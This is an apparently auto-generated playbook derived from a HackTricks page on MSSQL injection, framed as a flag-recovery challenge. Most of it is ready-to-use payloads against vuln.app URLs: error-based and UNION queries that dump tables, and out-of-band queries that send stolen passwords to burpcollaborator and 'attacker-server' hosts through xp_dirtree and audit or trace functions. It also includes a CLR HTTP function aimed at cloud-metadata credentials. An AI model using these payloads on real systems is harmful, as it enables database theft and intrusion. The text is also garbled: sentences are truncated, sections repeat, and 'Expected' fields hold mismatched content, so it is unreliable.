# MSSQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-122F96887965CC11`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/mssql-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/mssql-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

It may be possible to enumerate domain users via SQL injection inside a MSSQL server using the following MSSQL functions: SELECT DEFAULT_DOMAIN(): Get current domain name. master.dbo.fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator')): If you know the name of the domain (_DOMAIN_ in this example) this function will return the SID of the user Administrator in hex format. This will look like 0x01050000000[...]0000f401, note how the last 4 bytes are the number 500 in big endian format, which is the common ID of the user administrator.\ This function will allow you to know the ID of the domain (all the bytes except of the last 4). SUSER_SNAME(0x01050000000[...]0000e803) : This function will ret

## Concept

It may be possible to enumerate domain users via SQL injection inside a MSSQL server using the following MSSQL functions: SELECT DEFAULT_DOMAIN(): Get current domain name. master.dbo.fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator')): If you know the name of the domain (_DOMAIN_ in this example) this function will return the SID of the user Administrator in hex format. This will look like 0x01050000000[...]0000f401, note how the last 4 bytes are the number 500 in big endian format, which is the common ID of the user administrator.\ This function will allow you to know the ID of the domain (all the bytes except of the last 4). SUSER_SNAME(0x01050000000[...]0000e803) : This function will ret

## Objective

Reproduce the documented solution for MSSQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Active Directory enumeration
- Alternative Error-Based vectors
- fn_xe_file_target_read_file
- fn_xe_file_target_read_file` (command 2)

## Tools

python, file

## Phases

### enumeration: Active Directory enumeration

It may be possible to enumerate domain users via SQL injection inside a MSSQL server using the following MSSQL functions: SELECT DEFAULT_DOMAIN(): Get current domain name. master.dbo.fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator')): If you know the name of the domain (_DOMAIN_ in this example) this function will return the SID of the user Administrator in hex format. This will look like 0x01050000000[...]0000f401, note how the last 4 bytes are the number 500 in big endian format, which is th

```python
def get_sid(n):
	domain = '0x0105000000000005150000001c00d1bcd181f1492bdfc236'
	user = struct.pack('<I', int(n))
	user = user.hex()
	return f"{domain}{user}" #if n=1000, get SID of the user with ID 1000
```

**Expected:** return the SID of the user Administrator in hex format.

### analysis: **Alternative Error-Based vectors**

Error-based SQL injections typically resemble constructions such as +AND+1=@@version-- and variants based on the «OR» operator. Queries containing such expressions are usually blocked by WAFs. As a bypass, concatenate a string using the %2b character with the result of specific function calls that trigger a data type conversion error on sought-after data. Some examples of such functions: SUSER_NAME() USER_NAME() PERMISSIONS() DB_NAME() FILE_NAME() TYPE_NAME() COL_NAME() Example use of function U

Documented artifact:
https://vuln.app/getItem?id=1'%2buser_name(@@version)--

### analysis: `fn_xe_file_target_read_file`

It requires VIEW SERVER STATE permission on the server.

Documented artifact:
https://vuln.app/getItem?id= 1+and+exists(select+*+from+fn_xe_file_target_read_file('C:\*.xel','\\'%2b(select+pass+from+users+where+id=1)%2b'.064edw6l0h153w39ricodvyzuq0ood.burpcollaborator.net\1.xem',null,null))

### analysis: `fn_xe_file_target_read_file` (command 2)

It requires VIEW SERVER STATE permission on the server.

Documented artifact:
# Check if you have it
SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name='VIEW SERVER STATE';
# Or doing
Use master;
EXEC sp_helprotect 'fn_xe_file_target_read_file';

### analysis: `fn_get_audit_file`

It requires the CONTROL SERVER permission.

Documented artifact:
https://vuln.app/getItem?id= 1%2b(select+1+where+exists(select+*+from+fn_get_audit_file('\\'%2b(select+pass+from+users+where+id=1)%2b'.x53bct5ize022t26qfblcsxwtnzhn6.burpcollaborator.net\',default,default)))

### analysis: `fn_get_audit_file` (command 2)

It requires the CONTROL SERVER permission.

Documented artifact:
# Check if you have it
SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name='CONTROL SERVER';
# Or doing
Use master;
EXEC sp_helprotect 'fn_get_audit_file';

### analysis: `fn_trace_gettabe`

It requires the CONTROL SERVER permission.

Documented artifact:
https://vuln.app/ getItem?id=1+and+exists(select+*+from+fn_trace_gettable('\\'%2b(select+pass+from+users+where+id=1)%2b'.ng71njg8a4bsdjdw15mbni8m4da6yv.burpcollaborator.net\1.trc',default))

### analysis: `fn_trace_gettabe` (command 2)

It requires the CONTROL SERVER permission.

Documented artifact:
# Check if you have it
SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name='CONTROL SERVER';
# Or doing
Use master;
EXEC sp_helprotect 'fn_trace_gettabe';

### analysis: `xp_dirtree`, `xp_fileexists`, `xp_subdirs`

Stored procedures like xp_dirtree, though not officially documented by Microsoft, have been described by others online due to their utility in network operations within MSSQL. These procedures are often used in Out of Band Data exfiltration, as showcased in various examples and posts. The xp_dirtree stored procedure, for instance, is used to make network requests, but it's limited to only TCP port 445. The port number isn't modifiable, but it allows reading from network shares. The usage is demo

Documented artifact:
DECLARE @user varchar(100);
SELECT @user = (SELECT user);  
EXEC ('master..xp_dirtree "\\' + @user + '.attacker-server\\aa"');

**Expected:** showcased in various examples and posts.

### analysis: MSSQL User Defined Function - SQLHttp

Creating a CLR UDF (Common Language Runtime User Defined Function), which is code authored in any .NET language and compiled into a DLL, to be loaded within MSSQL for executing custom functions, is a process that requires dbo access. This means it is usually feasible only when the database connection is made as sa or with an Administrator role. A Visual Studio project and installation instructions are provided in this Github repository to facilitate the loading of the binary into MSSQL as a CLR

Documented artifact:
EXEC sp_add_trusted_assembly 0x35acf108139cdb825538daee61f8b6b07c29d03678a4f6b0a5dae41a2198cf64cefdb1346c38b537480eba426e5f892e8c8c13397d4066d4325bf587d09d0937,N'HttpDb, version=0.0.0.0, culture=neutral, publickeytoken=null, processorarchitecture=msil';

**Expected:** using System.Data.SqlTypes;
using System.Net;

public partial class UserDefinedFunctions
{
    [Microsoft.SqlServer.Server.SqlFunction]
    public static SqlString http(SqlString url)
    {
        var wc = new WebClient();
        var html = wc.DownloadString(url.Value);
        return new SqlString(html);
    }
}

### analysis: MSSQL User Defined Function - SQLHttp  (command 2)

Creating a CLR UDF (Common Language Runtime User Defined Function), which is code authored in any .NET language and compiled into a DLL, to be loaded within MSSQL for executing custom functions, is a process that requires dbo access. This means it is usually feasible only when the database connection is made as sa or with an Administrator role. A Visual Studio project and installation instructions are provided in this Github repository to facilitate the loading of the binary into MSSQL as a CLR

Documented artifact:
DECLARE @url varchar(max);
SET @url = 'http://{target_ip}/latest/meta-data/iam/security-credentials/s3fullaccess/';
SELECT dbo.http(@url);

**Expected:** using System.Data.SqlTypes;
using System.Net;

public partial class UserDefinedFunctions
{
    [Microsoft.SqlServer.Server.SqlFunction]
    public static SqlString http(SqlString url)
    {
        var wc = new WebClient();
        var html = wc.DownloadString(url.Value);
        return new SqlString(html);
    }
}

### exploitation: **Quick Exploitation: Retrieving Entire Table Contents in a Single Query**

Trick from here. A concise method for extracting the full content of a table in a single query involves utilizing the FOR JSON clause. This approach is more succinct than using the FOR XML clause, which requires a specific mode like "raw". The FOR JSON clause is preferred for its brevity. Here's how to retrieve the schema, tables, and columns from the current database: https://vuln.app/getItem?id=0xunion+select+null,@@version,null-- create table [test] ([id] int) insert [test] values(1) select [

Documented artifact:
https://vuln.app/getItem?id=-1'+union+select+null,concat_ws(0x3a,table_schema,table_name,column_name),null+from+information_schema.columns+for+json+auto--
In situations where error-based vectors are used, it's crucial to provide an alias or a name. This is because the output of expressions, if not provided with either, cannot be formatted as JSON. Here's an example of how this is done:

**Expected:** ### Retrieving the Current Query

[Trick from here](https://swarm.ptsecurity.com/advanced-mssql-injection-tricks/).

For users granted the `VIEW SERVER STATE` permission on the server, it's possible to see all executing sessions on the SQL Server instance. However, without this permission, users can only view their current session. The currently executing SQL query can be retrieved by accessing sys.dm_exec_requests and sys.dm_exec_sql_text:
...
To check if you have the VIEW SERVER STATE permission, the following query can be used:
...
## **Little tricks for WAF bypasses**

[Tricks also from here](https://swarm.ptsecurity.com/advanced-mssql-injection-tricks/)

Non-standard whitespace characters: %C2%85 или %C2%A0:
...
Scientific (0e) and hex (0x) notation for obfuscating UNION:
...
A period instead of a whitespace between FROM and a column name:
...
\N separator between SELECT and a throwaway column:
...
### WAF Bypass with unorthodox stacked queries

According to [**this blog post**](https://www.gosecure.net/blog/2023/06/21/aws-waf-clients-left-vulnerable-to-sql-injection-due-to-unorthodox-mssql-design-choice/) it's possible to stack queries in MSSQL without using ";":
...
So for e

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/mssql-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/mssql-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
